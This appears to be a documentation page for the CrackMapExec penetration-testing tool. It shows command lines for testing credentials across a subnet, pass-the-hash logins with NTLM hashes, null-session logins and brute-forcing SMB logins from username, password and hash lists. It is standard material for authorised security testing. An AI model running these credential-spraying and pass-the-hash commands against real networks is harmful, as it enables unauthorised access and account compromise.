# Using Credentials

The most basic way to test a set of of credentials across a network:

With a plaintext password: 
```
crackmapexec 172.16.0.1/24 -u username -p password
```

**Note:** When using usernames or passwords that contain special symbols, wrap them in single quotes to make your shell interpret it as a string:
```
crackmapexec 172.16.0.1/24 -u username -p 'Admin!123@'
```
#Passing-the-Hash
CME supports authenticating using Passing-The-Hash attacks with the ```-H``` flag:

```
crackmapexec 172.16.0.1/24 -u username -H LMHASH:NTHASH
```

```
crackmapexec 172.16.0.1/24 -u username -H NTHASH
```

# Null Sessions

You can log in with a null session by using '' as the username and/or password

Examples:

```
python crackmapexec.py 172.16.0.1/24 -u '' -p ''
```

# Brute-Forcing SMB

By specifying a file or multiple values with the ```-u```, ```-p``` and ```-H``` arguments, CME will automatically brute-force SMB logins for all targets:

Examples:
```
python crackmapexec.py 172.16.0.1/24 -u username1 -p password1 password2
```

```
python crackmapexec.py 172.16.0.1/24 -u username1 username2 -p password1
```

```
python crackmapexec.py 172.16.0.1/24 -u username1 username2 -H LMHASH:NTHASH LMHASH:NTHASH
```

```
python crackmapexec.py 172.16.0.1/24 -u ~/file_containing_usernames -p ~/file_containing_passwords
```

```
python crackmapexec.py 172.16.0.1/24 -u ~/file_containing_usernames -H ~/file_containing_ntlm_hashes
```
